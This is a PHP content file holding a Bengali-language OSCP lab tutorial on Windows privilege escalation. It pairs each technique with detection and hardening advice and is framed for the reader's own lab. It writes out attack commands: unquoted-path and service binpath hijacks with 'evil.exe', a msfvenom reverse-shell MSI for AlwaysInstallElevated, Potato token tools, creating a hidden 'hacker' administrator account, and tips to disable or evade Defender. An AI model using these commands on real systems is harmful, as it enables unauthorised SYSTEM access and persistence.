<?php
return [
    'title'   => 'Cyber Security Lab 12: Windows Privilege Escalation (OSCP) – WinPEAS, Service, Token ও AlwaysInstallElevated',
    'cat'     => 'security',
    'date'    => '2026-11-07',
    'level'   => 'Advanced',
    'time'    => '70 min lab',
    'image'   => '/images/blog/sec-lab-12-windows-privilege-escalation.svg',
    'summary' => 'Low-privilege Windows shell থেকে SYSTEM: manual enumeration ও WinPEAS, unquoted service path, weak service permission, SeImpersonate token (Potato), AlwaysInstallElevated, saved credential ও scheduled task – প্রতিটার detection ও fix সহ। নিজের lab-এ।',
    'lab'     => <<<'LAB'
@overview
Exploit দিয়ে প্রায়ই প্রথমে **low-privilege** user পাওয়া যায় (Lab 11); আসল লক্ষ্য **SYSTEM/Administrator**। OSCP-র সবচেয়ে গুরুত্বপূর্ণ দক্ষতা হলো privilege escalation: system-এর misconfiguration খুঁজে উপরে ওঠা।

Vector | কী
Unquoted service path | space-যুক্ত path, writable folder
Weak service permission | service binary/config বদলানো যায়
Token privilege | SeImpersonate/SeAssignPrimaryToken → Potato
AlwaysInstallElevated | MSI SYSTEM হিসেবে চলে
Saved creds | registry, unattend.xml, cmdkey
Scheduled task | writable task script

> warn: শুধু নিজের lab-এর Windows VM-এ (Lab 5)।

@scenario
Lab 11-এ Win10/Server-এ একটা low-priv shell (meterpreter বা RDP user)। লক্ষ্য: enumeration করে একটা privesc vector খুঁজে SYSTEM হওয়া, তারপর fix।

@objectives
- Manual enumeration (whoami /priv, systeminfo)
- WinPEAS automated enum
- Unquoted service path exploit
- Weak service permission
- Token impersonation (Potato)
- AlwaysInstallElevated
- Saved credential ও scheduled task
- Detection ও hardening

@requirements
- Lab 5-এর Windows VM, Lab 11-এর low-priv shell (বা local user)
- WinPEAS, accesschk, PowerUp (lab-এ transfer)

@topology
Low-priv shell → WinPEAS enum → vector → SYSTEM। (উপরের diagram)

@table
Vector | finding command | exploit
whoami /priv | SeImpersonatePrivilege | Potato
Unquoted path | service binpath space + writable | malicious exe
Service perm | accesschk SERVICE_CHANGE_CONFIG | binpath বদল
AlwaysInstall | reg query ...Installer | msfvenom MSI
Creds | cmdkey /list, unattend.xml | runas

@step Manual enumeration
#purpose
Tool ছাড়া প্রথম তথ্য (OSCP-তে manual বোঝা জরুরি)।
#config
[[term title="Who am I and what can I do"]]
C:\> whoami /priv
C:\> whoami /groups
C:\> systeminfo
C:\> net user ; net localgroup administrators
C:\> wmic qfe get HotFixID        # patch level
[[/term]]
#explain
- `whoami /priv`-এ **SeImpersonatePrivilege** থাকলে প্রায় সবসময় SYSTEM পাওয়া যায় (Potato)।
- `systeminfo`/`wmic qfe` দিয়ে missing patch → kernel exploit (Windows-Exploit-Suggester)।
#expected
Privilege, patch level জানা।

@step WinPEAS automated enumeration
#purpose
সব vector একসাথে স্বয়ংক্রিয়ভাবে।
#config
[[term title="Run WinPEAS"]]
C:\> winpeas.exe > peas.txt
# হাইলাইট: লাল/হলুদ = সম্ভাব্য privesc
[[/term]]
#explain
WinPEAS service, registry, credential, token, task সব enumerate করে রঙ দিয়ে দেখায়। PowerUp (PowerShell) বা Seatbelt বিকল্প। Output বিশাল – লাল অংশে ফোকাস।
#expected
Highlighted সম্ভাব্য vector।

@step Unquoted service path
#purpose
Space-যুক্ত unquoted path + writable folder = নিজের exe চালানো।
#config
[[term title="Unquoted service path"]]
C:\> wmic service get name,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows\\" | findstr /i /v """
# path: C:\Program Files\Some App\service.exe  (unquoted, space আছে)
C:\> icacls "C:\Program Files\Some App\"       # writable?
# writable হলে:
C:\> copy evil.exe "C:\Program Files\Some.exe"
C:\> sc stop svc & sc start svc                # Windows "Some.exe" চালায়
[[/term]]
#explain
Unquoted path-এ Windows প্রতিটা space-এ থেমে চেষ্টা করে: `C:\Program.exe`, `C:\Program Files\Some.exe`…। ঐ জায়গায় লেখার অধিকার থাকলে আমাদের exe service (SYSTEM) হিসেবে চলে।
#expected
Writable unquoted path exploit।

@step Weak service permission ও AlwaysInstallElevated
#purpose
আরও দুটো সাধারণ vector।
#config
[[term title="Service permission"]]
C:\> accesschk.exe -uwcqv user svc        # SERVICE_CHANGE_CONFIG?
C:\> sc config svc binpath= "C:\evil.exe"
C:\> sc stop svc & sc start svc
[[/term]]
[[term title="AlwaysInstallElevated"]]
C:\> reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
C:\> reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
# দুটোই 1 হলে:
$ msfvenom -p windows/x64/shell_reverse_tcp LHOST=.. LPORT=.. -f msi > evil.msi
C:\> msiexec /quiet /qn /i evil.msi       # SYSTEM হিসেবে চলে
[[/term]]
#explain
- Service binpath বদলানোর অধিকার থাকলে সেটাকে নিজের exe-তে পয়েন্ট করে restart।
- AlwaysInstallElevated দুটোই 1 = যেকোনো MSI SYSTEM হিসেবে install (খুবই সাধারণ misconfiguration)।
#expected
SYSTEM shell।

@step Token impersonation (Potato)
#purpose
SeImpersonatePrivilege থাকলে service account → SYSTEM।
#config
[[term title="Potato (SeImpersonate)"]]
C:\> whoami /priv | findstr SeImpersonate
# PrintSpoofer / GodPotato / JuicyPotato (OS version অনুযায়ী):
C:\> PrintSpoofer.exe -i -c cmd
C:\> GodPotato.exe -cmd "cmd /c whoami"
nt authority\system
[[/term]]
#explain
IIS/MSSQL/service account-এ প্রায়ই SeImpersonate থাকে; Potato-পরিবারের tool সেটাকে SYSTEM token-এ রূপান্তর করে। OS version-অনুযায়ী সঠিক tool (JuicyPotato পুরনো, PrintSpoofer/GodPotato নতুন)।
#expected
SYSTEM shell।

@step Detection ও hardening (defence)
#purpose
Privesc শেখার লক্ষ্য – বন্ধ করা।
#config
Vector | fix / detect
Unquoted path | path-এ quote (`"...\service.exe"`)
Service perm | least-privilege service ACL
Token/Potato | service account-এ unnecessary privilege সরান, patch
AlwaysInstallElevated | disable (0), GPO
Saved creds | unattend.xml মুছুন, cmdkey পরিষ্কার
সব | EDR, least privilege, patch, audit (Sysmon → SIEM Lab 17)
#explain
Sysmon + SIEM (Lab 17) service change, suspicious child process (service→cmd) ধরতে পারে। Attacker-এর enumeration-ও (WinPEAS, accesschk) log-এ দেখা যায়।
#expected
Hardening ও detection তালিকা।

@verify
[[term title="Verify"]]
C:\> whoami
nt authority\system
C:\> net user hacker P@ss123! /add & net localgroup administrators hacker /add   # proof (lab)
[[/term]]
- Low-priv থেকে SYSTEM হওয়া গেছে।
- কোন vector ব্যবহার হলো নথিভুক্ত।
- Fix জানা।

@trouble
Problem | Cause | Fix
WinPEAS block হয় | AV/Defender | lab-এ Defender off, বা obfuscate
Service restart করতে পারি না | অনুমতি নেই | অন্য vector
Potato কাজ করে না | OS version | সঠিক Potato variant
MSI চলে না | AlwaysInstall একটাই 1 | দুটোই লাগে
exe transfer fail | path/AV | meterpreter upload, certutil

@summary
Low-privilege Windows shell থেকে manual ও WinPEAS enumeration করে unquoted service path, weak service permission, AlwaysInstallElevated ও SeImpersonate (Potato) দিয়ে SYSTEM হলাম এবং প্রতিটার detection ও fix শিখলাম – OSCP-র মূল দক্ষতা, নিজের lab-এ।

@outcomes
- Windows privesc vector enumerate করতে পারবেন
- WinPEAS ও manual দুইভাবে কাজ করবেন
- Service, token ও MSI vector exploit করতে পারবেন
- Privesc detect ও hardening করতে পারবেন

@practice
1. PowerUp (PowerShell) দিয়ে একই enumeration করে তুলনা করুন।
2. Windows-Exploit-Suggester দিয়ে missing patch থেকে kernel exploit খুঁজুন।
3. Sysmon চালু করে আপনার privesc কী কী event তৈরি করে দেখুন (Lab 17-এর প্রস্তুতি)।

@seo
description: Cyber Security Lab 12 বাংলায়: Windows privilege escalation OSCP, WinPEAS, unquoted service path, weak service permission, SeImpersonate Potato, AlwaysInstallElevated ও hardening – নিজের lab-এ।
keywords: windows privilege escalation bangla, winpeas, unquoted service path, SeImpersonate potato, AlwaysInstallElevated, OSCP privesc, GodPotato
LAB,
];
